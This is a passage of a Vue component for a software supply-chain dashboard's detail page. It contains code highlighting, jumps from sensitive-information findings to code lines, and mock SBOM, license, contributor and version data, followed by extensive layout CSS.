  out = out.replace(/("(?:\\.|[^"\\])*")/g, (m) => keep(`<span class="sd-tk-str">${m}</span>`))
  out = out.replace(/\b([A-Za-z_$][\w$]*)\b/g, (m) => (JAVA_KEYWORDS.has(m) ? `<span class="sd-tk-kw">${m}</span>` : m))
  out = out.replace(/(@[A-Za-z_]\w*)/g, (m) => `<span class="sd-tk-anno">${m}</span>`)
  out = out.replace(/\b(\d+(?:\.\d+)?)\b/g, (m) => `<span class="sd-tk-num">${m}</span>`)
  out = out.replace(/\u0001(\d+)\u0001/g, (_, i) => stash[Number(i)])
  return out
}
/** 只有 .java 走高亮，其余文件按原文输出 */
function codeHtmlOf(line) {
  const text = line?.text || ''
  return activeFileName.value.endsWith('.java') ? highlightJava(text) : escapeHtml(text)
}

/* ===== 敏感信息：检测结果行 → 代码文件定位 ===== */
const activeFileName = ref(SENSITIVE_FILES[0].name)
const activeFileLines = computed(() => (SENSITIVE_FILES.find((file) => file.name === activeFileName.value) || SENSITIVE_FILES[0]).lines)
const activeTraceLine = ref(0)
const codeLineEls = new Map()
function setCodeLineRef(number, el) {
  if (el) codeLineEls.set(number, el)
  else codeLineEls.delete(number)
}
function activateFile(name) {
  if (activeFileName.value === name) return
  activeFileName.value = name
  codeLineEls.clear()
  activeTraceLine.value = 0
}
function focusTraceLine(trace) {
  activeFileName.value = trace.fileName
  activeTraceLine.value = trace.line
  nextTick(() => {
    const el = codeLineEls.get(trace.line)
    if (el && typeof el.scrollIntoView === 'function') {
      el.scrollIntoView({ block: 'center', behavior: 'smooth' })
    }
  })
}

/* ===== SBOM 数据 ===== */
const sbomData = {
  total: 86,
  direct: 7,
  transitive: 79,
  unique: 84,
  licenses: 12,
}
const sbomList = [
  { id: 1, group: 'org.apache.commons', artifact: 'commons-lang3', version: '3.17.0', license: 'Apache-2.0' },
  { id: 2, group: 'com.google.guava', artifact: 'guava', version: '33.3.1-jre', license: 'Apache-2.0' },
  { id: 3, group: 'org.slf4j', artifact: 'slf4j-api', version: '2.0.16', license: 'MIT' },
  { id: 4, group: 'com.fasterxml.jackson.core', artifact: 'jackson-databind', version: '2.18.2', license: 'Apache-2.0' },
  { id: 5, group: 'org.junit.jupiter', artifact: 'junit-jupiter-engine', version: '5.11.4', license: 'EPL-2.0' },
  { id: 6, group: 'net.bytebuddy', artifact: 'byte-buddy', version: '1.17.5', license: 'Apache-2.0' },
  { id: 7, group: 'org.mockito', artifact: 'mockito-core', version: '5.15.2', license: 'MIT' },
  { id: 8, group: 'org.hamcrest', artifact: 'hamcrest', version: '3.0', license: 'BSD-3-Clause' },
]

// 直接依赖占比（用于概览比例条）
const sbomDirectPct = computed(() => {
  const t = sbomData.direct + sbomData.transitive
  return t ? Math.round((sbomData.direct / t) * 100) : 0
})

/* ===== SBOM 风险分析（整合漏洞 + 依赖数据） ===== */
// 统计：漏洞总数 / 未知版本依赖 / 依赖组件总数
const sbomRiskStats = computed(() => ({
  // 合计口径：供应链静态漏洞 + 0Day，与漏洞 Tab 的概览卡同源，避免两处数字不一致
  vulnTotal: vulnAll.value.length,
  unknownDeps: depAll.value.filter((d) => d.version === 'UNKNOWN').length,
  depTotal: depAll.value.length,
}))

/* ===== 许可证数据（对接真实接口：列表 + 详情） ===== */
// 列表接口字段：name(许可证名称) / type(许可证类型) / approved(是否批准)
const licenseListRaw = [
  {
    id: 1,
    name: 'Apache License 2.0',
    type: 'apache',
    approved: true,
    detail: {
      name: 'Apache License 2.0',
      version: '3.28.0',
      type: 'apache',
      status: '已批准',
      permissions: ['commercial-use', 'modifications', 'distribution', 'patent-use', 'private-use'],
      limitations: ['trademark-use', 'liability', 'warranty'],
      conditions: ['include-copyright', 'document-changes'],
      description: 'A permissive license whose main conditions require preservation of copyright and license notices. Contributors provide an express grant of patent rights. Licensed works, modifications, and larger works may be distributed under different terms and without source code.',
    },
  },
  {
    id: 2,
    name: 'MIT License',
    type: 'mit',
    approved: true,
    detail: {
      name: 'MIT License',
      version: '3.28.0',
      type: 'mit',
      status: '已批准',
      permissions: ['commercial-use', 'modifications', 'distribution', 'private-use'],
      limitations: ['liability', 'warranty'],
      conditions: ['include-copyright'],
      description: 'A short, permissive license that allows reuse with few restrictions, requiring only that the original copyright notice is preserved. Licensed works, modifications, and larger works may be distributed under different terms and without source code.',
    },
  },
  {
    id: 3,
    name: 'BSD 3-Clause License',
    type: 'bsd',
    approved: true,
    detail: {
      name: 'BSD 3-Clause License',
      version: '3.28.0',
      type: 'bsd',
      status: '已批准',
      permissions: ['commercial-use', 'modifications', 'distribution', 'private-use'],
      limitations: ['liability', 'warranty'],
      conditions: ['include-copyright', 'document-changes'],
      description: 'A permissive license similar to MIT, with an additional clause prohibiting the use of contributors names to endorse derived products without permission.',
    },
  },
  {
    id: 4,
    name: 'GNU General Public License v3.0',
    type: 'gpl',
    approved: true,
    detail: {
      name: 'GNU General Public License v3.0',
      version: '3.28.0',
      type: 'gpl',
      status: '已批准',
      permissions: ['commercial-use', 'modifications', 'distribution', 'patent-use', 'private-use'],
      limitations: ['liability', 'warranty'],
      conditions: ['include-copyright', 'document-changes', 'disclose-source', 'same-license'],
      description: 'A strong copyleft license requiring derivative works to be licensed under the same terms and source code to be disclosed when the software is distributed.',
    },
  },
]

// 批准状态展示
const licApprovedLabel = (approved) => (approved ? '已批准' : '未批准')
const licApprovedClass = (approved) => (approved ? 'lic-st lic-st--ok' : 'lic-st lic-st--warn')

// 列表展示行
const licList = computed(() =>
  licenseListRaw.map((l) => ({
    id: l.id,
    name: l.name,
    type: l.type,
    approved: l.approved,
    approvedLabel: licApprovedLabel(l.approved),
    approvedClass: licApprovedClass(l.approved),
    permissionCount: l.detail?.permissions?.length || 0,
    limitationCount: l.detail?.limitations?.length || 0,
    conditionCount: l.detail?.conditions?.length || 0,
  }))
)

// 概览统计（全部基于列表真实字段）
const licStats = computed(() => {
  const list = licenseListRaw
  return {
    total: list.length,
    approved: list.filter((l) => l.approved).length,
    pending: list.filter((l) => !l.approved).length,
    typeCount: new Set(list.map((l) => l.type)).size,
  }
})

/* ===== 许可证分析（基于列表 + 详情真实字段） ===== */
// 单许可证属性结构：允许/受限/必要 数量与占比（大部分仓库只有一个许可证，按首个许可证分析）
const licAttrStruct = computed(() => {
  const d = licenseListRaw[0]?.detail || {}
  const permissions = d.permissions?.length || 0
  const limitations = d.limitations?.length || 0
  const conditions = d.conditions?.length || 0
  const total = permissions + limitations + conditions || 1
  return [
    { key: 'perm', label: '允许', count: permissions, pct: Math.round((permissions / total) * 100) },
    { key: 'lim', label: '受限', count: limitations, pct: Math.round((limitations / total) * 100) },
    { key: 'cond', label: '必要', count: conditions, pct: Math.round((conditions / total) * 100) },
  ]
})
// 集成风险：按许可证类型映射风险等级（低/中/高）
const RISK_BY_TYPE = {
  apache: '低', mit: '低', bsd: '低',
  epl: '中', mpl: '中', lgpl: '中',
  gpl: '高', agpl: '高', cddl: '中',
}
const licRiskLevel = computed(() => {
  const t = licenseListRaw[0]?.type || '未知'
  return RISK_BY_TYPE[t] || '中'
})
// 风险等级对应的样式 key
const licRiskKey = computed(() => {
  const map = { 低: 'low', 中: 'mid', 高: 'high' }
  return map[licRiskLevel.value] || 'mid'
})
// 风险等级展示配置
const RISK_LEVELS = [
  { key: '低', label: '低', cls: 'lic-risk--low' },
  { key: '中', label: '中', cls: 'lic-risk--mid' },
  { key: '高', label: '高', cls: 'lic-risk--high' },
]

/* ===== 属性占比环形图（echarts，数据来自 licAttrStruct） ===== */
const licAttrChartRef = ref(null)
let licAttrChart = null

function renderLicAttrChart() {
  if (!licAttrChart) return
  licAttrChart.setOption({
    backgroundColor: 'transparent',
    tooltip: { trigger: 'item', formatter: '{b}: {c} 项 ({d}%)' },
    color: ['#16a34a', '#dc2626', '#2563eb'],
    series: [{
      type: 'pie',
      radius: ['45%', '70%'],
      center: ['50%', '50%'],
      itemStyle: { borderRadius: 4, borderColor: '#fff', borderWidth: 2 },
      label: { show: false },
      emphasis: { scale: true },
      animationDuration: 600,
      data: licAttrStruct.value.map((s) => ({ name: s.label, value: s.count })),
    }],
  })
}

function initLicAttrChart() {
  if (!licAttrChartRef.value) return
  if (!licAttrChart) licAttrChart = echarts.init(licAttrChartRef.value)
  renderLicAttrChart()
  resizeLicAttrChart()
}

function resizeLicAttrChart() {
  licAttrChart?.resize()
}

function disposeLicAttrChart() {
  licAttrChart?.dispose()
  licAttrChart = null
}

// 详情接口 data 字段（点击卡片后按 id 取详情，抽屉展示）
const licDetailMap = Object.fromEntries(licenseListRaw.map((l) => [l.id, l.detail]))
const licDetail = ref(null)
function openLicDetail(l) {
  licDetail.value = licDetailMap[l.id] || null
}
function closeLicDetail() {
  licDetail.value = null
}

/** 当前软件版本的 SBOM 组件（按 PURL 去重，并带全局治理状态） */
const sbomItems = computed(() => {
  const it = govItem.value
  if (!it) return []
  return withGlobalState(dedupeByPurl(sbomOf(it)))
})

/** 依赖关系页签的组件统计（范围＝当前软件版本） */
const depStats2 = computed(() => {
  const list = sbomItems.value
  return {
    total: list.length,
    direct: list.filter((c) => c.depType === 'direct').length,
    transitive: list.filter((c) => c.depType === 'transitive').length,
    asset: list.filter((c) => c.globalState === 'asset').length,
    running: list.filter((c) => c.globalState === 'running').length,
    none: list.filter((c) => c.globalState === 'none').length,
  }
})

/** 依赖树节点的治理状态：按组件名匹配当前软件 SBOM（真实实现应按 PURL 精确匹配） */
function depState(d) {
  const name = d?.component_name || d?.artifact_id || ''
  const hit = sbomItems.value.find((c) => c.name === name)
  return hit ? hit.globalState : 'none'
}

/* ===== 贡献者数据 ===== */
const contribData = { total: 47, recent: 12, commits: 318 }
const scoreData = { scorecard: 4.8, criticality: 0.58 }
const contribList = [
  { name: 'Thomas Liu', commits: 128, pct: 40 },
  { name: 'Jane Doe', commits: 92, pct: 29 },
  { name: 'Alex Wang', commits: 58, pct: 18 },
  { name: 'Sarah Chen', commits: 25, pct: 8 },
  { name: 'Mike Zhang', commits: 15, pct: 5 },
]

/* ===== 版本数据 ===== */
const versionHistory = [
  { version: '2.3.7', score: '5.5', released: '2023-08-14', vulnCount: 3 },
  { version: '2.3.6', score: '5.4', released: '2023-07-01', vulnCount: 4 },
  { version: '2.3.5', score: '5.3', released: '2023-05-15', vulnCount: 5 },
  { version: '2.3.4', score: '5.2', released: '2023-04-01', vulnCount: 5 },
  { version: '2.3.3', score: '5.2', released: '2023-02-10', vulnCount: 6 },
  { version: '2.3.2', score: '5.1', released: '2022-12-05', vulnCount: 6 },
  { version: '2.3.1', score: '5.0', released: '2022-10-18', vulnCount: 7 },
  { version: '2.3.0', score: '5.0', released: '2022-09-01', vulnCount: 7 },
  { version: '2.2.9', score: '4.9', released: '2022-06-22', vulnCount: 8 },
  { version: '2.2.8', score: '4.9', released: '2022-04-13', vulnCount: 8 },
  { version: '2.2.7', score: '4.8', released: '2022-02-28', vulnCount: 9 },
  { version: '2.2.6', score: '4.8', released: '2021-12-09', vulnCount: 9 },
  { version: '2.2.5', score: '4.7', released: '2021-10-14', vulnCount: 10 },
  { version: '2.2.4', score: '4.7', released: '2021-08-05', vulnCount: 10 },
  { version: '2.2.3', score: '4.6', released: '2021-06-17', vulnCount: 11 },
  { version: '2.2.2', score: '4.6', released: '2021-04-08', vulnCount: 11 },
  { version: '2.2.1', score: '4.5', released: '2021-02-11', vulnCount: 12 },
  { version: '2.2.0', score: '4.5', released: '2020-12-03', vulnCount: 12 },
  { version: '2.1.9', score: '4.4', released: '2020-10-08', vulnCount: 13 },
]
</script>

<style scoped>
/* 详情页 + 右侧基线核查侧栏并排 */
/* 左详情 / 右核查侧栏：grid 同行等高，左侧不出现滚动框 */
.detail-page {
  display: grid;
  grid-template-columns: minmax(0, 1fr);
  gap: 16px;
  align-items: stretch;
}
.detail-page.has-check { grid-template-columns: minmax(0, 1fr) 340px; }
.detail-page > .detail {
  width: 100%;
  min-width: 0;
  margin-left: 0;
  margin-right: 0;
  box-sizing: border-box;
}
.detail-page :deep(.bcs) {
  position: static;
  width: 100%;
  height: auto;
  max-height: none;
  align-self: stretch;
}
@media (max-width: 1180px) {
  .detail-page.has-check { grid-template-columns: minmax(0, 1fr); }
}
/* ============================================================
   排版修复 — 保持原有浅色配色，仅修复布局问题
   ============================================================ */

/* --- 页面容器：增加左右边距避免内容贴边，底部留白 --- */
.detail { margin: 0; padding: 0 6px 24px; }

/* ============================================================
   HERO
   ============================================================ */
/* 标题下方信息标签：中性灰底 + 小圆角 */
.hero-tag-row {
  display: flex;
  flex-wrap: wrap;
  gap: 9px;
  margin-top: 10px;
}
.hero-tag {
  display: inline-flex;
  align-items: center;
  padding: 5px 10px;
  border-radius: 7px;
  background: #f7f8fa;
  font-size: 12.5px;
  line-height: 18px;
  color: #374151;
}
.hero-tag em {
  font-style: normal;
  color: #6b7280;
}
/* 漏洞数标签：淡蓝底，数字块嵌在右侧（右侧圆角、左侧直角） */
.hero-tag--vuln {
  gap: 7px;
  padding: 2px 2px 2px 10px;
  background: #cadcf3;
  color: #3a6cd0;
}
.hero-tag--vuln em { color: #2e60c6; }
.hero-tag-count {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  min-width: 22px;
  /* 外层标签高 26px，数字块 24px：上下各留 1px 底色，像嵌在里面 */
  height: 24px;
  padding: 0 8px;
  border-radius: 0 6px 6px 0;
  background: #fff;
  color: #2e60c6;
  font-size: 11.5px;
  font-weight: 600;
  line-height: 1;
}
.hero-card {
  background: linear-gradient(145deg, #ffffff, #fafbfc);
  border: 1px solid #e5e7eb;
  border-radius: 8px;
  box-shadow: 0 1px 3px rgba(0,0,0,0.04);
  overflow: hidden;
}
.hero-badge {
  display: inline-flex;
  align-items: center;
  gap: 6px;
  padding: 5px 13px;
  margin: 10px 0 0 18px;
  background: #ffffff;
  border-radius: 999px;
  font-size: 11px;
  font-weight: 600;
  border: 1px solid #bacaff;
  color: #3355c4;
  letter-spacing: 0.04em;
}
.hero-badge-ico { font-size: 13px; line-height: 1; }
.hero-badge-text { text-transform: uppercase; }

.hero-body {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  justify-content: space-between;
  gap: 10px 16px;
  padding: 8px 18px 12px;
}
.hero-lead { flex: 1 1 220px; min-width: 0; }
.hero-title {
  margin: 0 0 6px;
  font-size: clamp(20px, 2.4vw, 26px);
  font-weight: 700;
  color: #111827;
  line-height: 1.25;
  word-break: break-word;
  letter-spacing: -0.01em;
}

/* meta strip：改用 gap + 内边框代替零散的 divider span */
.hero-meta-strip {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 0;
}
.hero-meta-cell {
  display: flex;
  flex-direction: column;
  justify-content: center;
  gap: 3px;
  padding: 0 16px;
  min-width: 0;
}
.hero-meta-cell:first-of-type { padding-left: 0; }
.hero-meta-k {
  font-size: 10px;
  font-weight: 700;
  letter-spacing: 0.08em;
  text-transform: uppercase;
  color: #9ca3af;
  line-height: 1.2;
}
.hero-meta-v {
  font-size: clamp(13px, 1.8vw, 16px);
  font-weight: 700;
  line-height: 1.25;
  letter-spacing: -0.02em;
}
.hero-meta-v--ver { font-variant-numeric: tabular-nums; color: #2563eb; }
.hero-meta-v--score { font-variant-numeric: tabular-nums; color: #7c3aed; }
.hero-meta-v--vuln-line { font-weight: 600; color: #374151; }
.hero-meta-v--lang { color: #0d9488; }
.hero-meta-v--lic { color: #b45309; }
.hero-vuln-empty { color: #a8a8a8; font-weight: 500; }
.hero-vuln-num--high { color: #d03710; font-weight: 800; }

/* 分隔线：用 border-left 替代 span 分隔符，布局更稳定 */
.hero-meta-divider {
  width: 1px;
  flex-shrink: 0;
  align-self: stretch;
  min-height: 2.2rem;
  background: linear-gradient(180deg, transparent, #d1d5db 12%, #d1d5db 88%, transparent);
}

.hero-actions {
  display: flex;
  flex-wrap: wrap;
  gap: 8px;
  align-items: center;
  flex: 0 0 auto;
}

/* ===== Buttons ===== */
.btn {
  padding: 8px 16px;
  border-radius: 6px;
  font-size: 14px;
  cursor: pointer;
  border: 1px solid #e5e7eb;
  background: #fff;
  color: #374151;
  font-family: inherit;
  transition: all .15s;
}
.btn-ghost:hover { background: #f9fafb; border-color: #d1d5db; }
.btn-primary { background: #3861ce; border-color: #3861ce; color: #fff; font-weight: 600; }
.btn-primary:hover { filter: brightness(0.92); }
/* 下载 / 展开基线核查：品牌蓝 */
.btn-brand { background: #255ac4; border-color: #255ac4; color: #fff; }
.btn-brand:hover { background: #1f4dab; border-color: #1f4dab; filter: none; }
.btn:disabled { opacity: 0.4; cursor: not-allowed; }

@media (max-width: 720px) {
  .hero-card { padding: 0; }
  .hero-body { padding: 10px 14px 12px; }
}
@media (max-width: 480px) {
  .hero-actions { width: 100%; justify-content: flex-start; }
}

/* ============================================================
   TABS — 修复标签在窄屏溢出
   ============================================================ */
.tabs {
  display: flex;
  flex-wrap: nowrap;
  gap: 2px;
  margin-top: 12px;
  border-bottom: 1px solid #e5e7eb;
  padding: 0 2px 0;
  overflow-x: auto;
  -webkit-overflow-scrolling: touch;
  scrollbar-width: none;
}
.tabs::-webkit-scrollbar { display: none; }

.tab {
  position: relative;
  flex-shrink: 0;
  display: inline-flex;
  align-items: center;
  gap: 5px;
  padding: 10px 14px 12px;
  border: none;
  background: none;
  font-size: 13px;
  color: #6b7280;
  cursor: pointer;
  margin-bottom: -1px;
  white-space: nowrap;
  transition: color .15s;
  font-family: inherit;
  border-radius: 6px 8px 0 0;
}
.tab:hover { color: #111827; background: #f9fafb; }
.tab.is-active { color: #3861ce; font-weight: 600; }
.tab.is-active::after {
  content: '';
  position: absolute;
  left: 12px;
  right: 12px;
  bottom: 0;
  height: 3px;
  background: #3861ce;
  border-radius: 2px 2px 0 0;
}

/* 依赖关系页签：组件统计条 + 组件遴选入口 */
.dep-stats-bar {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 16px;
  margin-bottom: 12px;
  padding: 10px 14px;
  border: 1px solid #eef0f3;
  border-radius: 6px;
  background: #fff;
  font-size: 12.5px;
  color: #6b7280;
}
.dep-stat b { margin-left: 4px; color: #111827; font-weight: 600; }
.dep-pick-btn {
  margin-left: auto;
  padding: 6px 14px;
  border: 1px solid #3861ce;
  border-radius: 6px;
  background: #3861ce;
  font-family: inherit;
  font-size: 12.5px;
  color: #fff;
  cursor: pointer;
}
.dep-pick-btn:hover { background: #2f52b0; }
/* 依赖树节点的治理状态标签 */
.dep-state {
  margin-left: 6px;
  padding: 0 6px;
  border-radius: 6px;
  background: #f3f4f6;
  color: #9ca3af;
  font-size: 10.5px;
  line-height: 16px;
  white-space: nowrap;
}
.dep-state.is-asset { background: #ecfdf5; color: #059669; }
.dep-state.is-running { background: #eff6ff; color: #2563eb; }
.dep-state.is-failed { background: #fef2f2; color: #dc2626; }

.tab-panel { margin-top: 14px; min-height: 300px; }

/* ============================================================
   CARD GRID — 修复响应式断点，卡片不对齐问题
   ============================================================ */
.card-grid-2col {
  display: grid;
  /* 与「版本信息」页签同宽：卡片铺满内容区，不再两列各占一半显得窄 */
  grid-template-columns: minmax(0, 1fr);
  gap: 16px;
}
.card-grid-1col { display: grid; grid-template-columns: 1fr; gap: 16px; }
.card-grid-3col {
  display: grid;
  grid-template-columns: 1fr 1fr 1fr;
  gap: 16px;
}

@media (max-width: 860px) {
  .card-grid-3col { grid-template-columns: 1fr 1fr; }
}
/* 窄屏全部变单列 */
@media (max-width: 720px) {
  .card-grid-2col,
  .card-grid-3col { grid-template-columns: 1fr; }
}

/* ============================================================
   DEPS LAYOUT — 依赖关系 Tab：左侧依赖树 + 右侧三卡竖排
   ============================================================ */
/* ============================================================
   软件介绍 单列布局
   README 只保留两个模块（描述 / 使用指南）；
   基本信息、源码地址、参考信息依次堆叠在下方，不做左右分栏。
   ============================================================ */
/* 版本信息：左 README（7）/ 右基本信息（3） */
.sd-2col {
  display: grid;
  grid-template-columns: minmax(0, 7fr) minmax(0, 3fr);
  gap: 14px;
  align-items: stretch;
}
/* README 卡片：与右栏等高，内容留出内间距 */
.sd-2col-left { height: 100%; }
.sd-readme-panel {
  display: flex;
  flex-direction: column;
  height: 100%;
  min-height: 0;
}
.sd-readme-body {
  flex: 1;
  min-height: 0;
  padding: 14px 18px;
  font-size: 12.5px;
  line-height: 1.75;
  color: #4b5563;
}
.sd-readme-body .rd-h1 { margin: 0 0 8px; font-size: 18px; font-weight: 600; color: #111827; }
.sd-readme-body .rd-badges { display: flex; flex-wrap: wrap; gap: 6px; margin: 0 0 12px; }
.sd-readme-body .rd-badge {
  padding: 2px 8px;
  border-radius: 6px;
  background: #f3f4f6;
  color: #6b7280;
  font-size: 11px;
}
.sd-readme-body .rd-h2 {
  margin: 16px 0 6px;
  font-size: 14px;
  font-weight: 600;
  color: #111827;
  padding-bottom: 4px;
  border-bottom: 1px solid #f3f4f6;
}
.sd-readme-body .rd-ul { margin: 0 0 8px; padding-left: 18px; }
.sd-readme-body p { margin: 0 0 8px; }
.sd-readme-body .rd-pre {
  margin: 0 0 10px;
  padding: 10px 12px;
  border-radius: 6px;
  background: #0f172a;
  color: #e2e8f0;
  font-size: 12px;
  line-height: 1.6;
  overflow-x: auto;
}
.sd-readme-body .rd-pre code {
  font-family: ui-monospace, SFMono-Regular, Menlo, monospace;
  white-space: pre;
}
.sd-2col-left,
.sd-2col-right {
  display: flex;
  flex-direction: column;
  gap: 14px;
  min-width: 0;
}
@media (max-width: 1100px) {
  .sd-2col { grid-template-columns: minmax(0, 1fr); }
}

.sd-page {
  display: flex;
  flex-direction: column;
  gap: 14px;
}
/* ② 描述 | 使用指南 */
.sd-row-2 {
  display: grid;
  grid-template-columns: minmax(0, 1fr) minmax(0, 1fr);
  gap: 14px;
  /* 两张卡等高：行内拉伸，卡片自己撑满 */
  align-items: stretch;
}
/* 顶部一行条：基本信息四字段横排（键值同行，整体加宽留白） */
.sd-factbar {
  background: #fff;
  border: 1px solid #edf0f3;
  border-radius: 6px;
  padding: 16px 26px;
}
.sd-factbar-list {
  display: flex;
  flex-wrap: wrap;
  margin: 0;
}
.sd-fact-item {
  flex: 1 1 190px;
  min-width: 0;
  display: flex;
  align-items: baseline;
  gap: 12px;
  padding: 2px 26px;
  border-left: 1px solid #f1f3f5;
}
.sd-fact-item:first-child { padding-left: 0; border-left: none; }
.sd-fact-item dt {
  flex: none;
  font-size: 13.5px;
  color: #9ca3af;
}
.sd-fact-item dd {
  margin: 0;
  min-width: 0;
  font-size: 13.5px;
  color: #111827;
  overflow: hidden;
  text-overflow: ellipsis;
  white-space: nowrap;
}

.sd-row-2 > .sd-panel { height: 300px; display: flex; flex-direction: column; }
/* 卡片头部固定，正文区内部滚动 */
.sd-row-2 .sd-panel-body {
  flex: 1 1 auto;
  min-height: 0;
  overflow-y: auto;
  padding-right: 6px;
  scrollbar-width: thin;
  scrollbar-color: #d8dde3 transparent;
}
.sd-row-2 .sd-panel-body::-webkit-scrollbar { width: 6px; }
.sd-row-2 .sd-panel-body::-webkit-scrollbar-thumb {
  background: #d8dde3;
  border-radius: 3px;
}
.sd-row-2 .sd-panel-body::-webkit-scrollbar-track { background: transparent; }
/* 概览 / 指南：内边距放大，正文与代码块收紧，整体更耐看 */
.sd-row-2 .sd-panel { padding: 16px 18px 14px; }
.sd-row-2 .sd-card-title { font-size: 14px; }
.sd-row-2 .sd-card-hd { margin-bottom: 10px; }
.sd-row-2 .sd-readme-p { font-size: 12.5px; line-height: 1.62; margin-bottom: 8px; }
.sd-row-2 .sd-readme-p:last-child { margin-bottom: 0; }
.sd-row-2 .sd-feature-list { gap: 5px; padding-left: 16px; margin-top: 10px; }
.sd-row-2 .sd-feature-list li { font-size: 12.5px; line-height: 1.55; }
.sd-row-2 .sd-guide-note { font-size: 12px; margin-bottom: 10px; }
.sd-row-2 .sd-guide-label { font-size: 12px; margin-bottom: 5px; }
.sd-row-2 .sd-guide-grid { gap: 10px; }
.sd-row-2 .sd-pre {
  max-height: 84px;
  padding: 8px 58px 8px 10px;
  font-size: 11.5px;
  line-height: 1.45;
}
.sd-row-2 .sd-copy-btn { top: 5px; right: 5px; padding: 2px 7px; font-size: 11px; }

/* Markdown 片段样式（加粗 / 行内代码） */
.sd-readme-p strong { color: #111827; font-weight: 700; }
.sd-inline-code {
  padding: 1px 5px;
  border-radius: 4px;
  background: #f3f4f6;
  color: #3861ce;
  font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
  font-size: 11.5px;
}
@media (max-width: 1080px) {
  .sd-row-2 { grid-template-columns: 1fr; }
  /* 单列时不再等高，避免短卡被拉出大片空白 */
  .sd-row-2 > .sd-panel { height: auto; }
}

/* ③ 获取与验证 | 健康度 | 维护信息 */
.sd-row-3 {
  display: grid;
  grid-template-columns: repeat(3, minmax(0, 1fr));
  gap: 14px;
  /* 同一行内三张卡等高 */
  align-items: stretch;
}
.sd-row-3 > .sd-panel { height: 100%; }
@media (max-width: 1180px) {
  .sd-row-3 { grid-template-columns: repeat(2, minmax(0, 1fr)); }
}
@media (max-width: 820px) {
  .sd-row-3 { grid-template-columns: 1fr; }
  .sd-row-3 > .sd-panel { height: auto; }
}

/* 开源许可证可能有多个：逐个胶囊，允许换行 */
.sd-license-tags {
  display: flex;
  flex-wrap: wrap;
  gap: 6px 8px;
  align-items: center;
}

.sd-panel {
  background: #fff;
  border: 1px solid #edf0f3;
  border-radius: 6px;
  padding: 16px 18px 12px;
}

/* 健康度数值强调：风险项给颜色，正常项保持中性 */
.sd-val {
  font-weight: 700;
  font-variant-numeric: tabular-nums;
}
.sd-val--risk { color: #3861ce; }
.sd-val--warn { color: #d97706; }
.sd-val--ok { color: #111827; }
.sd-readme-p {
  margin: 0 0 12px;
  font-size: 14px;
  color: #4b5563;
  line-height: 1.65;
}
.sd-readme-p:last-child { margin-bottom: 0; }

/* 面板标题：红条 + 标题，左右两列共用一套 */
.sd-card-hd {
  display: flex;
  align-items: center;
  gap: 8px;
  margin-bottom: 12px;
}
.sd-card-bar {
  flex: none;
  width: 3px;
  height: 14px;
  border-radius: 2px;
  background: #3861ce;
}
.sd-card-title {
  margin: 0;
  font-size: 15px;
  font-weight: 700;
  color: #111827;
  line-height: 1.4;
}

/* 使用指南：环境要求一行 + 安装 / 快速开始两段 */
.sd-guide-note {
  display: flex;
  gap: 8px;
  align-items: baseline;
  margin: 0 0 16px;
  font-size: 13px;
  color: #4b5563;
  line-height: 1.6;
}
.sd-guide-note-label { flex: none; color: #9ca3af; }
/* 使用指南本身只占半宽，安装 / 快速开始改为上下堆叠，保证代码可读宽度 */
.sd-guide-grid {
  display: grid;
  grid-template-columns: 1fr;
  gap: 16px;
}
.sd-guide-block { margin-bottom: 0; }
.sd-guide-block:last-child { margin-bottom: 0; }
.sd-guide-label {
  margin: 0 0 8px;
  font-size: 13px;
  font-weight: 600;
  color: #374151;
}

/* 字段表 */
.sd-meta-dl { margin: 0; }
/* 三张信息卡并排：宽屏三列，中屏两列，窄屏单列 */
.sd-meta-row {
  display: grid;
  grid-template-columns: 84px 1fr;
  gap: 8px;
  padding: 8px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
}
.sd-meta-row:last-child { border-bottom: none; }
.sd-meta-row dt { color: #9ca3af; font-weight: 500; }
.sd-meta-row dd {
  margin: 0;
  color: #111827;
  min-width: 0;
  word-break: break-word;
}
/* 代码块（安装命令 / 快速开始） */
.sd-code-box {
  position: relative;
  border: 1px solid #e8eaed;
  border-radius: 6px;
  background: #fafbfc;
  overflow: hidden;
}
.sd-pre {
  margin: 0;
  padding: 14px 72px 14px 16px;
  overflow-x: auto;
  /* 限高 + 内部滚动：代码再长也不会把整页拉高 */
  max-height: 180px;
  overflow-y: auto;
  font-family: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
  font-size: 12.5px;
  line-height: 1.6;
  color: #374151;
  white-space: pre-wrap;
  word-break: break-word;
}
.sd-pre--tall { max-height: 180px; overflow-y: auto; }
.sd-copy-btn {
  position: absolute;
  top: 8px;
  right: 8px;
  padding: 4px 10px;
  border: 1px solid #e5e7eb;
  border-radius: 6px;
  background: #fff;
  color: #6b7280;
  font-size: 12px;
  cursor: pointer;
  transition: all 0.15s;
}
.sd-copy-btn:hover { border-color: #d1d5db; color: #374151; }
.sd-copy-btn.is-copied {
  border-color: rgba(22, 163, 74, 0.35);
  background: #f0fdf4;
  color: #16a34a;
}

/* 核心特性列表 */
.sd-feature-list {
  margin: 0;
  padding-left: 20px;
  display: flex;
  flex-direction: column;
  gap: 8px;
}
.sd-feature-list li {
  font-size: 14px;
  color: #4b5563;
  line-height: 1.6;
}
.sd-feature-list li::marker { color: #3861ce; }

/* 右栏：多链接 / 省略 */
.sd-meta-links {
  display: flex;
  flex-wrap: wrap;
  gap: 6px;
}
.sd-chip-link {
  display: inline-block;
  padding: 2px 8px;
  border: 1px solid #e8eaed;
  border-radius: 5px;
  background: #f9fafb;
  color: #374151;
  font-size: 12px;
  text-decoration: none;
}
.sd-chip-link:hover { border-color: rgba(56, 97, 206, 0.35); color: #3861ce; }
.sd-ellipsis {
  display: block;
  max-width: 100%;
  overflow: hidden;
  text-overflow: ellipsis;
  white-space: nowrap;
}

.deps-layout {
  display: grid;
  grid-template-columns: minmax(0, 1fr);
  gap: 16px;
  align-items: stretch;
}
.deps-side {
  display: flex;
  flex-direction: column;
  gap: 12px;
  min-width: 0;
}
/* 依赖统计卡内部间距微调，保证与上方两张图卡对齐 */
.deps-side .info-card-fill--fancy { align-self: stretch; }

@media (max-width: 860px) {
  .deps-layout { grid-template-columns: minmax(0, 1.2fr) minmax(0, 1fr); }
}
@media (max-width: 720px) {
  .deps-layout { grid-template-columns: 1fr; }
  /* 树卡回到普通流，不再跨行占满左列 */
  .info-card-fill--tree { grid-column: auto; grid-row: auto; }
}

